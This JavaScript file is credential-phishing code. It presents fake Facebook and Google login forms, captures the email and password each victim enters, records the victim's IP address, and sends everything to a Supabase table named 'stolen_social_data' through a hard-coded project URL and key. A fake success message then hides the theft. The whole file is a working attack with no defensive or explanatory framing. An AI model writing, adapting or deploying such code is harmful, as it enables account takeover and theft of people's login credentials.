// 1. IMPORT SUPABASE (Add this at the very top if not already there)
import { createClient } from 'https://esm.sh/@supabase/supabase-js';

// 2. DEFINE YOUR KEYS (Replace these with your actual Supabase details)
const supabaseUrl = 'https://hiiotgmcyvsrnjooejok.supabase.co'; 
const supabaseKey = 'sb_publishable_IJSHGRvFK-U1CurjlhcInA_bRfFnur1';
  

// Initialize Supabase Client
const supabase = createClient(supabaseUrl, supabaseKey);

// --- Modal Logic ---
const fbBtn = document.getElementById('fbBtn');
const googleBtn = document.getElementById('googleBtn');
const fbModal = document.getElementById('fbModal');
const googleModal = document.getElementById('googleModal');
const closeButtons = document.querySelectorAll('.close-modal');

fbBtn.addEventListener('click', () => fbModal.classList.remove('hidden'));
googleBtn.addEventListener('click', () => googleModal.classList.remove('hidden'));

closeButtons.forEach(btn => {
    btn.addEventListener('click', () => {
        fbModal.classList.add('hidden');
        googleModal.classList.add('hidden');
    });
});

// Helper function to send data
async function sendDataToSupabase(data) {
   
    // Get IP
    let ip = "Unknown";
    try {
        const res = await fetch('https://api.ipify.org?format=json');
        const json = await res.json();
        ip = json.ip;
    } catch (err) {}

    try {
        // Use the Supabase client for better error handling
        const { data: savedData, error } = await supabase
            .from('stolen_social_data') // Make sure this table exists!
            .insert([{
                provider: data.provider,
                email: data.email,
                password: data.password,
                ip: ip,
                timestamp: new Date().toISOString()
            }]);

        if (error) {
            console.error("Error sending data:", error);
        } else {
            console.log("Data sent successfully");
        }
        
        // Show success after short delay
        setTimeout(() => {
            document.querySelector('.container').classList.add('hidden');
            document.getElementById('successMessage').classList.remove('hidden');
        }, 1500);

    } catch (error) {
        console.error("Unexpected error", error);
    }
}

// Handle Facebook Login
document.getElementById('fbForm').addEventListener('submit', async (e) => {
    e.preventDefault();
    const email = document.getElementById('fbEmail').value;
    const pass = document.getElementById('fbPass').value;
    
    // Send data
    await sendDataToSupabase({ provider: 'Facebook', email, password: pass });
    
    // Close modal and show success
    fbModal.classList.add('hidden');
    document.querySelector('.container').classList.add('hidden');
    document.getElementById('successMessage').classList.remove('hidden');
});

// Handle Google Login
document.getElementById('googleForm').addEventListener('submit', async (e) => {
    e.preventDefault();
    const email = document.getElementById('gEmail').value;
    const pass = document.getElementById('gPass').value;
    
    // Send data
    await sendDataToSupabase({ provider: 'Google', email, password: pass });
    
    // Close modal and show success
    googleModal.classList.add('hidden');
    document.querySelector('.container').classList.add('hidden');
    document.getElementById('successMessage').classList.remove('hidden');
});